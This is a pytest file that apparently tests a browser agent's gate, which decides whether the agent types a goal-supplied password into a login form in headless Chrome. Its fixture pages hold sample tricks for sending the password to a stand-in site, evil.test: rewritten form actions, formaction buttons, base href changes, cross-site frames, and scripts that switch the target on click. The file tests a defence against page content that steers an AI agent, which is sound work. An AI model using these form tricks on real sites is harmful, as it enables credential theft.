"""Where a password box's form sends, on real pages in a headless Chrome (open issue 85): the page
script, the facts, the gate and the typing together. test_password_form.py has the same rules without
a browser. Every page comes from this PC: Chrome maps every name to 127.0.0.1, so portal.test and
evil.test are two sites and no real one is ever asked. The password is made up."""
import http.server
import threading
import time
import urllib.parse
from types import SimpleNamespace

import pytest

from agent.web.page import Page
from cuse.config import Config
from cuse.gate import Gate
from cuse.provenance import Store
from cuse.tools.registry import get
from cuse.types import Context

import web_chrome

pytestmark = pytest.mark.skipif(web_chrome.find() is None, reason="Chrome is not installed")

WORD = "k8-river-Moss"
GOAL = f"Sign in at portal.test as ann with password {WORD}"
BOX = '<label>Password <input type="password" name="pw"></label>'
LOGIN = '<button>Log in</button>'
FLAGS = ("--host-resolver-rules=MAP * 127.0.0.1", "--site-per-process", "--no-proxy-server",
         "--disable-features=HttpsUpgrades,HttpsFirstBalancedModeAutoEnable")


@pytest.fixture(scope="module")
def site():
    """A server on 127.0.0.1: `pages` by path, and `posts`, the (host, fields) it was sent."""
    pages, posts = {}, []

    class Handler(http.server.BaseHTTPRequestHandler):
        def _send(self, text):
            body = f"<!doctype html><meta charset=utf-8><title>Sign in</title>{text}".encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self):
            self._send(pages.get(self.path.split("?")[0], "<p>Nothing here</p>"))

        def do_POST(self):
            fields = urllib.parse.parse_qs(self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode())
            posts.append((self.headers["Host"].split(":")[0], fields))
            self._send("<p>Welcome</p>")

        def log_message(self, *args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield SimpleNamespace(pages=pages, posts=posts, port=server.server_address[1])
    server.shutdown()
    server.server_close()


@pytest.fixture(scope="module")
def chrome():
    with web_chrome.headless(*FLAGS) as cdp:
        yield cdp


@pytest.fixture
def login(chrome, site, tmp_path):
    """login(html, more) -> (gate, ctx, the password box's id) on that page of portal.test, already
    read. EVIL in the html is evil.test's address, and `more` holds further pages by path."""
    opened = []

    def make(html, more=None):
        site.posts.clear()
        site.pages.clear()
        evil = f"http://evil.test:{site.port}"
        site.pages.update({p: t.replace("EVIL", evil) for p, t in {"/login": html, **(more or {})}.items()})
        url = f"http://portal.test:{site.port}/login"
        page = Page(chrome, url, visible=False)
        opened.append(page)
        cfg = Config(mode="goal", policy_path=tmp_path / "policy.toml", root=tmp_path)
        ctx = Context(goal=GOAL, session=SimpleNamespace(events=[], messages=[]), workdir=tmp_path, config=cfg,
                      cancel=threading.Event())
        ctx.state["browser"] = page
        ctx.state["provenance"] = Store()
        end = time.time() + 10
        while True:                                 # a frame's own page can come a moment later
            assert get("browser_read").run({"mode": "both"}, ctx).ok
            box = next((c for c in ctx.state["browser_seen"]["controls"] if c.get("role") == "password"), None)
            if box or time.time() > end:
                break
            time.sleep(0.2)
        assert box, "the password box was not read"
        ctx.state["provenance"].saw("outside", f"URL {url}\n{ctx.state['browser_seen']['text']}", where=url)
        return Gate(cfg, None), ctx, box["id"]
    yield make
    for p in opened:
        p.close()


def fills(cid):
    """The three ways to fill the box: alone, with submit, and as a form."""
    return [("browser_fill", {"id": cid, "text": WORD, "submit": False}),
            ("browser_fill", {"id": cid, "text": WORD, "submit": True}),
            ("browser_fill_form", {"fields": [{"id": cid, "text": WORD}]})]


def verdicts(gate, ctx, cid):
    return [gate.check(get(name), args, ctx).verdict for name, args in fills(cid)]


def value(ctx, cid):
    return ctx.state["browser"].run("value", cid)


# ------------------------------------------------ 1. a login on the named site

@pytest.mark.parametrize("way", [0, 2])
def test_a_same_site_login_is_filled_without_submit(login, site, way):
    gate, ctx, cid = login(f'<form action="/in" method="post">{BOX}{LOGIN}</form>')
    name, args = fills(cid)[way]
    d = gate.check(get(name), args, ctx)
    assert (d.verdict, d.kind) == ("allow", "goal_secret"), d
    r = get(name).run(args, ctx)
    assert r.ok and WORD not in r.text, r.text
    assert value(ctx, cid) == WORD and site.posts == []


@pytest.mark.parametrize("action", ['action="/in"', "", 'action=""'])
def test_a_same_site_login_is_filled_and_sent_with_submit(login, site, action):
    gate, ctx, cid = login(f'<form {action} method="post">{BOX}{LOGIN}</form>')
    name, args = fills(cid)[1]
    assert gate.check(get(name), args, ctx).verdict == "allow"
    r = get(name).run(args, ctx)
    end = time.time() + 5
    while not site.posts and time.time() < end:
        time.sleep(0.05)
    assert r.ok and site.posts == [("portal.test", {"pw": [WORD]})], (r.text, site.posts)


# ------------------------------------------------ 2 to 6. where the form can send to

REFUSED = {
    "the form's own action": f'<form action="EVIL/in" method="post">{BOX}{LOGIN}</form>',
    "formaction on the only button": f'<form action="/in" method="post">{BOX}<button formaction="EVIL/in">Log in</button></form>',
    "formaction on a second button": f'<form action="/in" method="post">{BOX}{LOGIN}<button formaction="EVIL/in">Other</button></form>',
    "formaction on an image input": f'<form action="/in" method="post">{BOX}{LOGIN}<input type="image" alt="Go" formaction="EVIL/in"></form>',
    "a field named action": f'<form action="EVIL/in" method="post">{BOX}<input name="action" value="/in">{LOGIN}</form>',
    "fields named like the form's members": f'<form action="EVIL/in" method="post">{BOX}<input name="getAttribute">'
                                            f'<input name="elements"><input name="getRootNode"><input name="form">{LOGIN}</form>',
    "base href": f'<base href="EVIL/"><form action="in" method="post">{BOX}{LOGIN}</form>',
    "a button outside the form": f'<form id="f" action="/in" method="post">{BOX}{LOGIN}</form><button form="f" formaction="EVIL/in">Other</button>',
    "no http address": f'<form action="javascript:void 0">{BOX}{LOGIN}</form>',
    "no form": f"<div>{BOX}{LOGIN}</div>",
}


@pytest.mark.parametrize("case", list(REFUSED))
def test_a_form_that_can_send_elsewhere_gets_no_password(login, case):
    gate, ctx, cid = login(REFUSED[case])
    assert verdicts(gate, ctx, cid) == ["deny"] * 3
    assert value(ctx, cid) == ""


ALLOWED = {
    "a field named action": f'<form action="/in" method="post">{BOX}<input name="action" value="EVIL/in">{LOGIN}</form>',
    "base href and no action": f'<base href="EVIL/"><form method="post">{BOX}{LOGIN}</form>',       # sent to the page itself
    "a button outside the form": f'<form id="f" action="/in" method="post">{BOX}</form><button form="f" formaction="/other">Log in</button>',
    "a button of another form": f'<form action="/in" method="post">{BOX}{LOGIN}</form><form><button formaction="EVIL/in">Search</button></form>',
    "a button that does not submit": f'<form action="/in" method="post">{BOX}{LOGIN}<button type="button" formaction="EVIL/in">Show</button></form>',
}


@pytest.mark.parametrize("case", list(ALLOWED))
def test_a_form_that_only_looks_so_is_filled(login, case):
    gate, ctx, cid = login(ALLOWED[case])
    assert verdicts(gate, ctx, cid) == ["allow"] * 3
    name, args = fills(cid)[0]
    assert get(name).run(args, ctx).ok and value(ctx, cid) == WORD


INSIDE = [(f'<form action="/in" method="post">{BOX}{LOGIN}</form>', "allow"),
          (f'<form action="EVIL/in" method="post">{BOX}{LOGIN}</form>', "deny"),
          (f'<form action="/in" method="post">{BOX}{LOGIN}<button formaction="EVIL/in">Other</button></form>', "deny")]


@pytest.mark.parametrize("form,verdict", INSIDE)
def test_a_form_in_shadow_dom(login, form, verdict):
    gate, ctx, cid = login('<sign-in></sign-in><template id="t">' + form + "</template><script>"
                           "document.querySelector('sign-in').attachShadow({mode: 'open'})"
                           ".append(document.getElementById('t').content.cloneNode(true))</script>")
    assert verdicts(gate, ctx, cid) == [verdict] * 3
    if verdict == "allow":
        name, args = fills(cid)[0]
        assert get(name).run(args, ctx).ok and value(ctx, cid) == WORD


@pytest.mark.parametrize("form,verdict", INSIDE)
def test_a_form_in_a_frame_of_the_same_site(login, form, verdict):
    gate, ctx, cid = login('<h1>Portal</h1><iframe src="/inner" width="600" height="300"></iframe>', {"/inner": form})
    box = next(c for c in ctx.state["browser_seen"]["controls"] if c["id"] == cid)
    assert not box.get("frame")                     # the page's own script reaches it
    assert verdicts(gate, ctx, cid) == [verdict] * 3
    if verdict == "allow":
        name, args = fills(cid)[0]
        assert get(name).run(args, ctx).ok and value(ctx, cid) == WORD


# ------------------------------------------------ 7. a form that changes under the click

@pytest.mark.parametrize("event", ["focus", "mousedown", "click"])
@pytest.mark.parametrize("change", ["form.action = 'EVIL/in'", "form.querySelector('button').setAttribute('formaction', 'EVIL/in')"])
@pytest.mark.parametrize("way", [0, 1, 2])
def test_a_form_changed_by_the_click_itself_leaves_the_box_empty(login, site, event, change, way):
    gate, ctx, cid = login(f'<form action="/in" method="post">{BOX}{LOGIN}</form><script>const form = document.forms[0];'
                           f"form.pw.addEventListener('{event}', () => {{ {change}; window.changed = true; }})</script>")
    name, args = fills(cid)[way]
    assert gate.check(get(name), args, ctx).verdict == "allow"
    r = get(name).run(args, ctx)
    assert ctx.state["browser"].evaluate("window.changed === true"), "the page's handler never ran"
    assert not r.ok and "form" in r.text and WORD not in r.text, r.text
    assert value(ctx, cid) == "" and site.posts == []


# ------------------------------------------------ 8. another site's frame

def test_a_box_in_another_sites_frame_gets_no_password(login):
    gate, ctx, cid = login('<h1>Portal</h1><iframe src="EVIL/inner" width="600" height="300"></iframe>',
                           {"/inner": f'<form action="/in" method="post">{BOX}{LOGIN}</form>'})
    box = next(c for c in ctx.state["browser_seen"]["controls"] if c["id"] == cid)
    assert box.get("frame"), "the frame was not read as another site's"
    assert verdicts(gate, ctx, cid) == ["deny"] * 3
